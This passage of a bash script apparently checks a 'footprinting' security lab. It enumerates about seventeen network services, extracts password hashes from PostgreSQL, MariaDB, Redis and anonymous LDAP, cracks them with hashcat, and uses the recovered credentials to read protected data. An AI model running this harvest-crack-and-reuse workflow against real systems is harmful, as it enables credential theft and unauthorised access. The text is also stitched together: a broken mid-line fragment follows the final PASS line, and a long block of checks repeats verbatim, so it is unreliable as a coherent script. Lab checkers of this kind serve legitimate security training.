postgres_roles="$(PGPASSWORD=123456789 psql -h "$HOST" -U admin -d footprinting -Atqc "SELECT rolname FROM pg_catalog.pg_roles WHERE rolname='finance_ro'")"
grep -Fxq 'finance_ro' <<<"$postgres_roles"
echo "PASS PostgreSQL: pg_roles role enumeration"

if PGPASSWORD=123456789 psql -h "$HOST" -U admin -d footprinting -Atqc "SELECT rolpassword FROM pg_catalog.pg_authid WHERE rolname='finance_ro'" >"$tmp/postgres-authid-denied.log" 2>&1; then
  echo "Non-superuser admin unexpectedly read pg_authid password hashes." >&2
  exit 1
fi
echo "PASS PostgreSQL: pg_authid password hash catalog access denied"

postgres_columns="$(PGPASSWORD=123456789 psql -h "$HOST" -U admin -d footprinting -Atqc "SELECT column_name FROM information_schema.columns WHERE table_schema='public' AND table_name='app_config' ORDER BY ordinal_position")"
grep -Fxq 'config_key' <<<"$postgres_columns"
grep -Fxq 'config_value' <<<"$postgres_columns"
echo "PASS PostgreSQL: information_schema column enumeration"

postgres_output="$(PGPASSWORD=123456789 psql -h "$HOST" -U admin -d footprinting -Atqc 'SELECT marker FROM public.audit_marker')"
grep -Fxq "$POSTGRES_FLAG" <<<"$postgres_output"
echo "PASS PostgreSQL: public audit record retrieval"

postgres_hash="$(PGPASSWORD=123456789 psql -h "$HOST" -U admin -d footprinting -Atqc "SELECT config_value FROM public.app_config WHERE config_key='finance_password_hash'")"
if [[ ! "$postgres_hash" =~ ^md5[0-9a-f]{32}$ ]]; then
  printf 'Unexpected PostgreSQL MD5 password hash format: %s\n' "$postgres_hash" >&2
  exit 1
fi
printf '%s:finance_ro\n' "${postgres_hash#md5}" > "$tmp/postgres-md5.hash"
hashcat -m 12 -a 0 "$tmp/postgres-md5.hash" /usr/local/share/footprinting-ftp-wordlist.txt --potfile-path="$tmp/postgres-hashcat.pot" --outfile="$tmp/postgres-hashcat-cracked.txt" --quiet >"$tmp/postgres-hashcat.log" 2>&1 || true
if ! grep -Fq 'password' "$tmp/postgres-hashcat-cracked.txt" 2>/dev/null; then
  printf 'Hashcat did not recover the PostgreSQL MD5 password. Output:\n%s\n' "$(cat "$tmp/postgres-hashcat.log")" >&2
  exit 1
fi
echo "PASS PostgreSQL: MD5 mode 12 offline password recovery"

if PGPASSWORD=123456789 psql -h "$HOST" -U admin -d footprinting -Atqc 'SELECT marker FROM finance.audit_archive' >"$tmp/postgres-admin-denied.log" 2>&1; then
  echo "Low-privilege admin unexpectedly read the finance schema." >&2
  exit 1
fi
echo "PASS PostgreSQL: original admin denied on finance schema"

postgres_private="$(PGPASSWORD=password psql -h "$HOST" -U finance_ro -d footprinting -Atqc 'SELECT marker FROM finance.audit_archive')"
grep -Fxq "$POSTGRES_PRIVATE_FLAG" <<<"$postgres_private"
if PGPASSWORD=password psql -h "$HOST" -U finance_ro -d footprinting -Atqc "INSERT INTO finance.audit_archive (id, marker) VALUES (2, 'write-check')" >"$tmp/postgres-write-denied.log" 2>&1; then
  echo "PostgreSQL finance_ro unexpectedly permits INSERT." >&2
  exit 1
fi
echo "PASS PostgreSQL: recovered finance_ro reads private archive and cannot write"

telnet_output="$(HOST="$HOST" expect <<'EOF'
set timeout 8
log_user 1
spawn telnet $env(HOST) 23
expect "login:"
send "pi\r"
expect "Password:"
send "1234567\r"
expect -re {\$ }
send "cat telnet-note.txt\r"
expect -re {TTP\{footprinting_telnet_4f82b9\}}
send "exit\r"
expect eof
EOF
)"
grep -Fq "$TELNET_FLAG" <<<"$telnet_output"
echo "PASS Telnet: plaintext login and remote file access"

rsh_output="$(rsh-redone-rsh -l support "$HOST" 'cat rsh-note.txt')"
grep -Fxq "RSH trust marker: $RSH_FLAG" <<<"$rsh_output"
echo "PASS RSH: .rhosts trust and remote command execution"

finger_list="$(finger "@$HOST")"
grep -Fq "operator" <<<"$finger_list"
finger_output="$(finger "operator@$HOST")"
grep -Fq "$FINGER_FLAG" <<<"$finger_output"
echo "PASS Finger: user enumeration and profile disclosure"

radius_output="$(printf 'User-Name = "guest"\nUser-Password = "password"\nNAS-IP-Address = 127.0.0.1\n' | radclient -x -t 3 -r 1 "$HOST:1812" auth testing123 2>&1)"
grep -Fq 'Access-Accept' <<<"$radius_output"
grep -Fq "$RADIUS_FLAG" <<<"$radius_output"
echo "PASS RADIUS: Access-Request authentication and Reply-Message"

irc_output="$(printf 'NICK ttpguest\r\nUSER ttpguest 0 * :TTP Guest\r\nMOTD\r\nQUIT\r\n' | nc -w 4 "$HOST" 6667 || true)"
if ! grep -Fq "$IRC_FLAG" <<<"$irc_output"; then
  printf 'IRC MOTD response did not expose expected marker. Response:\n%s\n' "$irc_output" >&2
  exit 1
fi
echo "PASS IRC: client registration and MOTD retrieval"

echo "FOOTPRINTING_ALL_SERVICE_FLAGS=PASS"
 "$tmp/rsync-legacy-sync.sha256"; then
  echo "Rsync deployment credential fingerprint is not a SHA-256 digest." >&2
  exit 1
fi
hashcat -m 1400 -a 0 "$tmp/rsync-legacy-sync.sha256" /usr/local/share/footprinting-ftp-wordlist.txt --potfile-path="$tmp/rsync-hashcat.pot" --outfile="$tmp/rsync-hashcat-cracked.txt" --quiet >"$tmp/rsync-hashcat.log" 2>&1 || true
if ! grep -Fq 'password' "$tmp/rsync-hashcat-cracked.txt" 2>/dev/null; then
  printf 'Hashcat did not recover the rsync module password. Output:\n%s\n' "$(cat "$tmp/rsync-hashcat.log")" >&2
  exit 1
fi
echo "PASS rsync: SHA-256 mode 1400 offline password recovery"

rsync_private_unauth="$(rsync --list-only "rsync://${HOST}/finance/" 2>&1 || true)"
if ! grep -Eiq 'auth failed|password' <<<"$rsync_private_unauth"; then
  printf 'Rsync finance module did not enforce authentication. Response:\n%s\n' "$rsync_private_unauth" >&2
  exit 1
fi
printf 'password\n' > "$tmp/rsync.password"
chmod 0600 "$tmp/rsync.password"
rsync_private_list="$(rsync --password-file="$tmp/rsync.password" --list-only "rsync://finance_ro@${HOST}/finance/")"
grep -Fq 'quarterly-archive.txt' <<<"$rsync_private_list"
rsync --password-file="$tmp/rsync.password" "rsync://finance_ro@${HOST}/finance/quarterly-archive.txt" "$tmp/rsync-quarterly-archive.txt" >/dev/null
grep -Fq "$RSYNC_PRIVATE_FLAG" "$tmp/rsync-quarterly-archive.txt"
: > "$tmp/rsync-write-check.txt"
if rsync --password-file="$tmp/rsync.password" "$tmp/rsync-write-check.txt" "rsync://finance_ro@${HOST}/finance/write-check.txt" >"$tmp/rsync-write.log" 2>&1; then
  echo "Rsync finance module unexpectedly permits writes." >&2
  exit 1
fi
if ! grep -Fqi 'read only' "$tmp/rsync-write.log"; then
  printf 'Rsync finance module failed for a reason other than its read-only policy. Response:\n%s\n' "$(cat "$tmp/rsync-write.log")" >&2
  exit 1
fi
echo "PASS rsync: authenticated private archive read and read-only boundary"

(
  cd "$tmp"
  tftp "$HOST" -c get network.cfg
)
grep -Fq "$TFTP_FLAG" "$tmp/network.cfg"
echo "PASS TFTP: configuration retrieval"

snmp_descr="$(snmpget -v2c -c public -On -t 3 -r 1 "$HOST" .1.3.6.1.2.1.1.1.0)"
grep -Fq 'Northstar network appliance' <<<"$snmp_descr"
echo "PASS SNMP: sysDescr identification"

snmp_name="$(snmpget -v2c -c public -On -t 3 -r 1 "$HOST" .1.3.6.1.2.1.1.5.0)"
grep -Fq 'ns-file-node' <<<"$snmp_name"
echo "PASS SNMP: sysName retrieval"

snmp_contact="$(snmpget -v2c -c public -On -t 3 -r 1 "$HOST" .1.3.6.1.2.1.1.4.0)"
grep -Fq 'noc@northstar.ttp' <<<"$snmp_contact"
echo "PASS SNMP: sysContact retrieval"

snmp_output="$(snmpwalk -v2c -c public -On -t 3 -r 1 "$HOST" .1.3.6.1.2.1.1.6.0)"
grep -Fq "$SNMP_FLAG" <<<"$snmp_output"
echo "PASS SNMP: standard sysLocation OID and public flag"

snmp_extend="$(snmpwalk -v2c -c public -On -t 3 -r 1 "$HOST" .1.3.6.1.4.1.8072.1.3.2.3.1.2)"
grep -Fq "$SNMP_PRIVATE_FLAG" <<<"$snmp_extend"
echo "PASS SNMP: NET-SNMP extend output and second flag"

if snmpset -v2c -c public -t 3 -r 1 "$HOST" .1.3.6.1.2.1.1.6.0 s 'Changed Location' >"$tmp/snmp-set.log" 2>&1; then
  echo "SNMP public community unexpectedly permits SET." >&2
  exit 1
fi
echo "PASS SNMP: read-only community rejects SET"

redis_noauth="$(redis-cli -h "$HOST" PING 2>&1 || true)"
if ! grep -Fq 'NOAUTH' <<<"$redis_noauth"; then
  printf 'Redis accepted unauthenticated PING. Response:\n%s\n' "$redis_noauth" >&2
  exit 1
fi
echo "PASS Redis: default user disabled and authentication required"

redis_info="$(redis-cli -h "$HOST" --user audit -a auditpass --no-auth-warning INFO server)"
grep -Fq 'redis_version:' <<<"$redis_info"
echo "PASS Redis: authenticated INFO server query"

redis_keys="$(redis-cli -h "$HOST" --user audit -a auditpass --no-auth-warning --scan --pattern 'public:*')"
grep -Fq 'public:audit_flag' <<<"$redis_keys"
grep -Fq 'public:archive_password_sha256' <<<"$redis_keys"
echo "PASS Redis: SCAN public namespace enumeration"

redis_type="$(redis-cli -h "$HOST" --user audit -a auditpass --no-auth-warning --raw TYPE public:archive_password_sha256)"
grep -Fxq 'string' <<<"$redis_type"
echo "PASS Redis: TYPE key data-type identification"

redis_output="$(redis-cli -h "$HOST" --user audit -a auditpass --no-auth-warning --raw GET public:audit_flag)"
grep -Fxq "$REDIS_FLAG" <<<"$redis_output"
echo "PASS Redis: public namespace flag retrieval"

redis_hash="$(redis-cli -h "$HOST" --user audit -a auditpass --no-auth-warning --raw GET public:archive_password_sha256)"
printf '%s\n' "$redis_hash" > "$tmp/redis-archive.sha256"
if ! grep -Eq '^[a-f0-9]{64}$' "$tmp/redis-archive.sha256"; then
  printf 'Unexpected Redis archive password hash format: %s\n' "$redis_hash" >&2
  exit 1
fi
hashcat -m 1400 -a 0 "$tmp/redis-archive.sha256" /usr/local/share/footprinting-ftp-wordlist.txt --potfile-path="$tmp/redis-hashcat.pot" --outfile="$tmp/redis-hashcat-cracked.txt" --quiet >"$tmp/redis-hashcat.log" 2>&1 || true
if ! grep -Fq 'password' "$tmp/redis-hashcat-cracked.txt" 2>/dev/null; then
  printf 'Hashcat did not recover the Redis archive password. Output:\n%s\n' "$(cat "$tmp/redis-hashcat.log")" >&2
  exit 1
fi
echo "PASS Redis: SHA-256 mode 1400 offline password recovery"

redis_audit_denied="$(redis-cli -h "$HOST" --user audit -a auditpass --no-auth-warning GET archive:audit_flag 2>&1 || true)"
if ! grep -Fq 'NOPERM' <<<"$redis_audit_denied"; then
  printf 'Redis audit user unexpectedly accessed archive namespace. Response:\n%s\n' "$redis_audit_denied" >&2
  exit 1
fi
echo "PASS Redis: audit user denied on archive namespace"

redis_private="$(redis-cli -h "$HOST" --user archive -a password --no-auth-warning --raw GET archive:audit_flag)"
grep -Fxq "$REDIS_PRIVATE_FLAG" <<<"$redis_private"
redis_write_denied="$(redis-cli -h "$HOST" --user archive -a password --no-auth-warning SET archive:audit_flag write-check 2>&1 || true)"
if ! grep -Fq 'NOPERM' <<<"$redis_write_denied"; then
  printf 'Redis archive user unexpectedly permits SET. Response:\n%s\n' "$redis_write_denied" >&2
  exit 1
fi
echo "PASS Redis: recovered archive user reads private key and remains read-only"

memcached_stats="$(printf 'version\r\nstats\r\nstats items\r\nquit\r\n' | nc -w 3 "$HOST" 11211)"
if ! grep -Eq '^VERSION 1\.' <<<"$memcached_stats"; then
  printf 'Memcached version response missing. Response:\n%s\n' "$memcached_stats" >&2
  exit 1
fi
grep -Fq 'STAT curr_items 2' <<<"$memcached_stats"
grep -Fq 'STAT items:' <<<"$memcached_stats"
echo "PASS Memcached: version, stats and slab item metadata"

memcached_output="$(printf 'get audit_flag\r\nget migration_note\r\nquit\r\n' | nc -w 3 "$HOST" 11211)"
grep -Fq 'VALUE audit_flag 0' <<<"$memcached_output"
grep -Fq "$MEMCACHED_FLAG" <<<"$memcached_output"
grep -Fq 'VALUE migration_note 0' <<<"$memcached_output"
grep -Fq "$MEMCACHED_PRIVATE_FLAG" <<<"$memcached_output"
grep -Fq 'END' <<<"$memcached_output"
echo "PASS Memcached: text-protocol retrieval of both independent cache values"

dav_listing="$(curl --silent --show-error -w '\nHTTP_STATUS:%{http_code}' -X PROPFIND -H 'Depth: 1' -H 'Content-Type: application/xml' --data '<?xml version="1.0"?><propfind xmlns="DAV:"><prop><displayname/></prop></propfind>' "http://${HOST}/")"
dav_listing_decoded="$(printf '%s' "$dav_listing" | sed -e 's/%7[Bb]/{/g' -e 's/%7[Dd]/}/g')"
if ! grep -Fq "$WEBDAV_FLAG" <<<"$dav_listing_decoded"; then
  printf 'WebDAV PROPFIND did not expose expected resource. Response:\n%s\n' "$dav_listing" >&2
  exit 1
fi
grep -q 'HTTP_STATUS:207' <<<"$dav_listing"
echo "PASS WebDAV: PROPFIND resource enumeration"

smtp_output="$(printf 'EHLO audit.ttp\r\nVRFY guest\r\nVRFY missing-user\r\nMAIL FROM:<guest@northstar.ttp>\r\nRCPT TO:<audit@northstar.ttp>\r\nQUIT\r\n' | nc -w 3 "$HOST" 25)"
grep -Fq '220 mail.northstar.ttp ESMTP' <<<"$smtp_output"
grep -Fq '250-PIPELINING' <<<"$smtp_output"
if ! grep -Eq '^252 .*guest' <<<"$smtp_output"; then
  printf 'SMTP VRFY did not return the expected guest response. Response:\n%s\n' "$smtp_output" >&2
  exit 1
fi
if ! grep -Eq '^550 .*unknown' <<<"$smtp_output"; then
  printf 'SMTP VRFY did not reject the unknown mailbox. Response:\n%s\n' "$smtp_output" >&2
  exit 1
fi
if ! grep -Fq '550 5.1.1' <<<"$smtp_output" || ! grep -Fq "$SMTP_FLAG" <<<"$smtp_output"; then
  printf 'SMTP recipient policy response did not expose the expected audit marker. Response:\n%s\n' "$smtp_output" >&2
  exit 1
fi
echo "PASS SMTP: ESMTP capability, VRFY enumeration and recipient-policy flag retrieval"

smtp_relay="$(printf 'EHLO audit.ttp\r\nMAIL FROM:<guest@northstar.ttp>\r\nRCPT TO:<outside@example.net>\r\nQUIT\r\n' | nc -w 3 "$HOST" 25)"
if ! grep -Fq 'Relay access denied' <<<"$smtp_relay"; then
  printf 'SMTP unexpectedly permits unauthenticated external relay. Response:\n%s\n' "$smtp_relay" >&2
  exit 1
fi
echo "PASS SMTP: unauthenticated external relay rejected"

imap_output="$(curl --silent --show-error --user 'guest:12345' "imap://$HOST/INBOX/;MAILINDEX=1")"
if ! grep -Fq "$IMAP_FLAG" <<<"$imap_output"; then
  printf 'IMAP INBOX retrieval did not expose expected message. Response:\n%s\n' "$imap_output" >&2
  exit 1
fi
echo "PASS IMAP: authenticated INBOX message retrieval"

imap_capability="$(curl --silent --show-error --user 'guest:12345' --request 'CAPABILITY' "imap://$HOST/")"
grep -Fq 'IMAP4rev1' <<<"$imap_capability"
imap_list="$(curl --silent --show-error --user 'guest:12345' --request 'LIST "" "*"' "imap://$HOST/")"
if ! grep -Fq 'Archive' <<<"$imap_list"; then
  printf 'IMAP LIST did not expose the Archive folder. Response:\n%s\n' "$imap_list" >&2
  exit 1
fi
imap_archive="$(curl --silent --show-error --user 'guest:12345' "imap://$HOST/Archive/;MAILINDEX=1")"
if ! grep -Fq "$IMAP_PRIVATE_FLAG" <<<"$imap_archive"; then
  printf 'IMAP Archive retrieval did not expose the expected message. Response:\n%s\n' "$imap_archive" >&2
  exit 1
fi
echo "PASS IMAP: folder enumeration, Archive selection and second message retrieval"

pop3_output="$(curl --silent --show-error --user 'admin:password' "pop3://$HOST/1")"
if ! grep -Fq "$POP3_FLAG" <<<"$pop3_output"; then
  printf 'POP3 first message retrieval did not expose expected marker. Response:\n%s\n' "$pop3_output" >&2
  exit 1
fi
pop3_session="$(printf 'USER admin\r\nPASS password\r\nSTAT\r\nLIST\r\nUIDL\r\nRETR 1\r\nRETR 2\r\nQUIT\r\n' | nc -w 3 "$HOST" 110)"
if ! grep -Fq '+OK 2 ' <<<"$pop3_session"; then
  printf 'POP3 STAT did not report two mailbox messages. Response:\n%s\n' "$pop3_session" >&2
  exit 1
fi
grep -Fq "$POP3_FLAG" <<<"$pop3_session"
grep -Fq "$POP3_PRIVATE_FLAG" <<<"$pop3_session"
echo "PASS POP3: STAT/LIST/UIDL and retrieval of both messages"

ldap_root="$(ldapsearch -LLL -x -H "ldap://$HOST" -s base -b "" namingContexts supportedLDAPVersion)"
grep -Fq 'namingContexts: dc=northstar,dc=ttp' <<<"$ldap_root"
grep -Fq 'supportedLDAPVersion: 3' <<<"$ldap_root"
echo "PASS LDAP: Root DSE and naming context discovery"

ldap_base="$(ldapsearch -LLL -x -H "ldap://$HOST" -b 'dc=northstar,dc=ttp' -s base '(objectClass=organization)' o dc)"
grep -Fq 'o: Northstar' <<<"$ldap_base"
echo "PASS LDAP: Base-scope directory query"

ldap_one="$(ldapsearch -LLL -x -H "ldap://$HOST" -b 'dc=northstar,dc=ttp' -s one '(objectClass=organizationalUnit)' ou)"
grep -Fq 'ou: people' <<<"$ldap_one"
echo "PASS LDAP: one-level organizational unit enumeration"

ldap_people="$(ldapsearch -LLL -x -H "ldap://$HOST" -b 'ou=people,dc=northstar,dc=ttp' -s sub '(objectClass=inetOrgPerson)' uid objectClass)"
grep -Fq 'uid: archive' <<<"$ldap_people"
grep -Fq 'objectClass: inetOrgPerson' <<<"$ldap_people"
echo "PASS LDAP: subtree filter and objectClass enumeration"

ldap_hash_output="$(ldapsearch -LLL -o ldif-wrap=no -x -H "ldap://$HOST" -b 'uid=archive,ou=people,dc=northstar,dc=ttp' -s base '(objectClass=inetOrgPerson)' uid userPassword)"
ldap_hash_b64="$(sed -n 's/^userPassword:: //p' <<<"$ldap_hash_output")"
if [ -n "$ldap_hash_b64" ]; then
  printf '%s' "$ldap_hash_b64" | base64 -d > "$tmp/ldap-archive.ssha"
else
  sed -n 's/^userPassword: //p' <<<"$ldap_hash_output" > "$tmp/ldap-archive.ssha"
fi
if ! grep -Fq '{SSHA}' "$tmp/ldap-archive.ssha"; then
  printf 'LDAP anonymous search did not expose the expected SSHA value. Response:\n%s\n' "$ldap_hash_output" >&2
  exit 1
fi
hashcat -m 111 -a 0 "$tmp/ldap-archive.ssha" /usr/local/share/footprinting-ftp-wordlist.txt --potfile-path="$tmp/ldap-hashcat.pot" --outfile="$tmp/ldap-hashcat-cracked.txt" --quiet >"$tmp/ldap-hashcat.log" 2>&1 || true
if ! grep -Fq 'password' "$tmp/ldap-hashcat-cracked.txt" 2>/dev/null; then
  printf 'Hashcat did not recover the LDAP SSHA password. Output:\n%s\n' "$(cat "$tmp/ldap-hashcat.log")" >&2
  exit 1
fi
echo "PASS LDAP: anonymous SSHA disclosure and Hashcat mode 111 recovery"

ldap_anon_private="$(ldapsearch -LLL -x -H "ldap://$HOST" -b 'uid=archive,ou=people,dc=northstar,dc=ttp' -s base '(objectClass=inetOrgPerson)' description)"
if grep -Fq "$LDAP_PRIVATE_FLAG" <<<"$ldap_anon_private"; then
  echo "LDAP private description unexpectedly readable anonymously." >&2
  exit 1
fi
echo "PASS LDAP: anonymous access denied to protected description"

ldap_authenticated="$(ldapsearch -LLL -x -H "ldap://$HOST" -D 'uid=archive,ou=people,dc=northstar,dc=ttp' -w "$LDAP_PASS" -b 'uid=archive,ou=people,dc=northstar,dc=ttp' -s base '(objectClass=inetOrgPerson)' description)"
grep -Fq "$LDAP_PRIVATE_FLAG" <<<"$ldap_authenticated"
echo "PASS LDAP: recovered credential bind and protected attribute retrieval"

ldap_output="$(ldapsearch -LLL -x -H "ldap://$HOST" -b 'uid=guest,ou=people,dc=northstar,dc=ttp' -s base '(objectClass=inetOrgPerson)' description)"
grep -Fq "$LDAP_FLAG" <<<"$ldap_output"
echo "PASS LDAP: public guest description flag retrieval"

mysql_version="$(mariadb --connect-timeout=3 -h "$HOST" -u mysql -p"$MYSQL_PASS" --batch --skip-column-names -e 'SELECT VERSION()')"
if ! grep -qi 'MariaDB' <<<"$mysql_version"; then
  printf 'Expected MariaDB version string. Received: %s\n' "$mysql_version" >&2
  exit 1
fi
echo "PASS MariaDB: engine and version identification"

mysql_databases="$(mariadb --connect-timeout=3 -h "$HOST" -u mysql -p"$MYSQL_PASS" --batch --skip-column-names -e 'SHOW DATABASES')"
grep -Fxq 'footprinting' <<<"$mysql_databases"
if grep -Fxq 'finance' <<<"$mysql_databases"; then
  echo "Low-privilege MariaDB account unexpectedly lists finance database." >&2
  exit 1
fi
echo "PASS MariaDB: database enumeration and visibility boundary"

mysql_tables="$(mariadb --connect-timeout=3 -h "$HOST" -u mysql -p"$MYSQL_PASS" --batch --skip-column-names -e 'SHOW TABLES FROM footprinting')"
grep -Fxq 'app_config' <<<"$mysql_tables"
grep -Fxq 'audit_marker' <<<"$mysql_tables"
echo "PASS MariaDB: schema table enumeration"

mysql_columns="$(mariadb --connect-timeout=3 -h "$HOST" -u mysql -p"$MYSQL_PASS" --batch --skip-column-names -e "SELECT COLUMN_NAME FROM information_schema.columns WHERE table_schema='footprinting' AND table_name='app_config' ORDER BY ORDINAL_POSITION")"
grep -Fxq 'config_key' <<<"$mysql_columns"
grep -Fxq 'config_value' <<<"$mysql_columns"
echo "PASS MariaDB: information_schema column enumeration"

mysql_output="$(mariadb --connect-timeout=3 -h "$HOST" -u mysql -p"$MYSQL_PASS" --batch --skip-column-names -e 'SELECT marker FROM footprinting.audit_marker')"
grep -Fxq "$MYSQL_FLAG" <<<"$mysql_output"
echo "PASS MariaDB: public audit record retrieval"

mysql_hash="$(mariadb --connect-timeout=3 -h "$HOST" -u mysql -p"$MYSQL_PASS" --batch --skip-column-names -e "SELECT config_value FROM footprinting.app_config WHERE config_key='finance_password_hash'")"
printf '%s\n' "${mysql_hash#\*}" > "$tmp/mariadb-native.hash"
if [ "${mysql_hash:0:1}" != "*" ] || [ "${#mysql_hash}" -ne 41 ]; then
  printf 'Unexpected MySQL native password hash format: %s\n' "$mysql_hash" >&2
  exit 1
fi
hashcat -m 300 -a 0 "$tmp/mariadb-native.hash" /usr/local/share/footprinting-ftp-wordlist.txt --potfile-path="$tmp/mariadb-hashcat.pot" --outfile="$tmp/mariadb-hashcat-cracked.txt" --quiet >"$tmp/mariadb-hashcat.log" 2>&1 || true
if ! grep -Fq 'password' "$tmp/mariadb-hashcat-cracked.txt" 2>/dev/null; then
  printf 'Hashcat did not recover the MariaDB native password. Output:\n%s\n' "$(cat "$tmp/mariadb-hashcat.log")" >&2
  exit 1
fi
echo "PASS MariaDB: native password hash mode 300 recovery"

mysql_service_user="$(mariadb --connect-timeout=3 -h "$HOST" -u mysql -p"$MYSQL_PASS" --batch --skip-column-names -e "SELECT config_value FROM footprinting.app_config WHERE config_key='finance_user'")"
grep -Fxq 'finance_ro' <<<"$mysql_service_user"
if mariadb --connect-timeout=3 -h "$HOST" -u mysql -p"$MYSQL_PASS" --batch --skip-column-names -e 'SELECT marker FROM finance.audit_archive' >"$tmp/mariadb-denied.log" 2>&1; then
  echo "Low-privilege MariaDB account unexpectedly reads finance archive." >&2
  exit 1
fi
echo "PASS MariaDB: low-privilege account denied on finance database"

mysql_private="$(mariadb --connect-timeout=3 -h "$HOST" -u finance_ro -p"$MYSQL_PASS" --batch --skip-column-names -D finance -e 'SELECT marker FROM audit_archive')"
grep -Fxq "$MYSQL_PRIVATE_FLAG" <<<"$mysql_private"
if mariadb --connect-timeout=3 -h "$HOST" -u finance_ro -p"$MYSQL_PASS" -D finance -e "INSERT INTO audit_archive (id, marker) VALUES (2, 'write-check')" >"$tmp/mariadb-write.log" 2>&1; then
  echo "Finance read-only account unexpectedly permits INSERT." >&2
  exit 1
fi
echo "PASS MariaDB: recovered account reads private archive and cannot write"

postgres_version="$(PGPASSWORD=123456789 psql -h "$HOST" -U admin -d footprinting -Atqc "SELECT split_part(current_setting('server_version'), '.', 1)")"
grep -Fxq '15' <<<"$postgres_version"
echo "PASS PostgreSQL: server version identification"

postgres_databases="$(PGPASSWORD=123456789 psql -h "$HOST" -U admin -d footprinting -Atqc "SELECT datname FROM pg_catalog.pg_database WHERE datname='footprinting'")"
grep -Fxq 'footprinting' <<<"$postgres_databases"
echo "PASS PostgreSQL: database enumeration"

postgres_schemas="$(PGPASSWORD=123456789 psql -h "$HOST" -U admin -d footprinting -Atqc "SELECT nspname FROM pg_catalog.pg_namespace WHERE nspname='finance'")"
grep -Fxq 'finance' <<<"$postgres_schemas"
echo "PASS PostgreSQL: pg_catalog schema enumeration"

postgres_tables="$(PGPASSWORD=123456789 psql -h "$HOST" -U admin -d footprinting -Atqc "SELECT tablename FROM pg_catalog.pg_tables WHERE schemaname='finance'")"
grep -Fxq 'audit_archive' <<<"$postgres_tables"
echo "PASS PostgreSQL: table enumeration across schema permission boundary"

postgres_roles="$(PGPASSWORD=123456789 psql -h "$HOST" -U admin -d footprinting -Atqc "SELECT rolname FROM pg_catalog.pg_roles WHERE rolname='finance_ro'")"
grep -Fxq 'finance_ro' <<<"$postgres_roles"
echo "PASS PostgreSQL: pg_roles role enumeration"

if PGPASSWORD=123456789 psql -h "$HOST" -U admin -d footprinting -Atqc "SELECT rolpassword FROM pg_catalog.pg_authid WHERE rolname='finance_ro'" >"$tmp/postgres-authid-denied.log" 2>&1; then
  echo "Non-superuser admin unexpectedly read pg_authid password hashes." >&2
  exit 1
fi
echo "PASS PostgreSQL: pg_authid password hash catalog access denied"

postgres_columns="$(PGPASSWORD=123456789 psql -h "$HOST" -U admin -d footprinting -Atqc "SELECT column_name FROM information_schema.columns WHERE table_schema='public' AND table_name='app_config' ORDER BY ordinal_position")"
grep -Fxq 'config_key' <<<"$postgres_columns"
grep -Fxq 'config_value' <<<"$postgres_columns"
echo "PASS PostgreSQL: information_schema column enumeration"

postgres_output="$(PGPASSWORD=123456789 psql -h "$HOST" -U admin -d footprinting -Atqc 'SELECT marker FROM public.audit_marker')"
grep -Fxq "$POSTGRES_FLAG" <<<"$postgres_output"
echo "PASS PostgreSQL: public audit record retrieval"

postgres_hash="$(PGPASSWORD=123456789 psql -h "$HOST" -U admin -d footprinting -Atqc "SELECT config_value FROM public.app_config WHERE config_key='finance_password_hash'")"
if [[ ! "$postgres_hash" =~ ^md5[0-9a-f]{32}$ ]]; then
  printf 'Unexpected PostgreSQL MD5 password hash format: %s\n' "$postgres_hash" >&2
  exit 1
fi
printf '%s:finance_ro\n' "${postgres_hash#md5}" > "$tmp/postgres-md5.hash"
hashcat -m 12 -a 0 "$tmp/postgres-md5.hash" /usr/local/share/footprinting-ftp-wordlist.txt --potfile-path="$tmp/postgres-hashcat.pot" --outfile="$tmp/postgres-hashcat-cracked.txt" --quiet >"$tmp/postgres-hashcat.log" 2>&1 || true
if ! grep -Fq 'password' "$tmp/postgres-hashcat-cracked.txt" 2>/dev/null; then
  printf 'Hashcat did not recover the PostgreSQL MD5 password. Output:\n%s\n' "$(cat "$tmp/postgres-hashcat.log")" >&2
  exit 1
fi
echo "PASS PostgreSQL: MD5 mode 12 offline password recovery"

if PGPASSWORD=123456789 psql -h "$HOST" -U admin -d footprinting -Atqc 'SELECT marker FROM finance.audit_archive' >"$tmp/postgres-admin-denied.log" 2>&1; then
  echo "Low-privilege admin unexpectedly read the finance schema." >&2
  exit 1
fi
echo "PASS PostgreSQL: original admin denied on finance schema"

postgres_private="$(PGPASSWORD=password psql -h "$HOST" -U finance_ro -d footprinting -Atqc 'SELECT marker FROM finance.audit_archive')"
grep -Fxq "$POSTGRES_PRIVATE_FLAG" <<<"$postgres_private"
if PGPASSWORD=password psql -h "$HOST" -U finance_ro -d footprinting -Atqc "INSERT INTO finance.audit_archive (id, marker) VALUES (2, 'write-check')" >"$tmp/postgres-write-denied.log" 2>&1; then
  echo "PostgreSQL finance_ro unexpectedly permits INSERT." >&2
  exit 1
fi
echo "PASS PostgreSQL: recovered finance_ro reads private archive and cannot write"

telnet_output="$(HOST="$HOST" expect <<'EOF'
set timeout 8
log_user 1
spawn telnet $env(HOST) 23
expect "login:"
send "pi\r"
expect "Password:"
send "1234567\r"
expect -re {\$ }
send "cat telnet-note.txt\r"
expect -re {TTP\{footprinting_telnet_4f82b9\}}
send "exit\r"
expect eof
EOF
)"
grep -Fq "$TELNET_FLAG" <<<"$telnet_output"
echo "PASS Telnet: plaintext login and remote file access"

rsh_output="$(rsh-redone-rsh -l support "$HOST" 'cat rsh-note.txt')"
grep -Fxq "RSH trust marker: $RSH_FLAG" <<<"$rsh_output"
echo "PASS RSH: .rhosts trust and remote command execution"

finger_list="$(finger "@$HOST")"
grep -Fq "operator" <<<"$finger_list"
finger_output="$(finger "operator@$HOST")"
grep -Fq "$FINGER_FLAG" <<<"$finger_output"
echo "PASS Finger: user enumeration and profile disclosure"

radius_output="$(printf 'User-Name = "guest"\nUser-Password = "password"\nNAS-IP-Address = 127.0.0.1\n' | radclient -x -t 3 -r 1 "$HOST:1812" auth testing123 2>&1)"
grep -Fq 'Access-Accept' <<<"$radius_output"
grep -Fq "$RADIUS_FLAG" <<<"$radius_output"
echo "PASS RADIUS: Access-Request authentication and Reply-Message"

irc_output="$(printf 'NICK ttpguest\r\nUSER ttpguest 0 * :TTP Guest\r\nMOTD\r\nQUIT\r\n' | nc -w 4 "$HOST" 6667 || true)"
if ! grep -Fq "$IRC_FLAG" <<<"$irc_output"; then
  printf 'IRC MOTD response did not expose expected marker. Response:\n%s\n' "$irc_output" >&2
  exit 1
fi
echo "PASS IRC: client registration and MOTD retrieval"

echo "FOOTPRINTING_ALL_SERVICE_FLAGS=PASS"
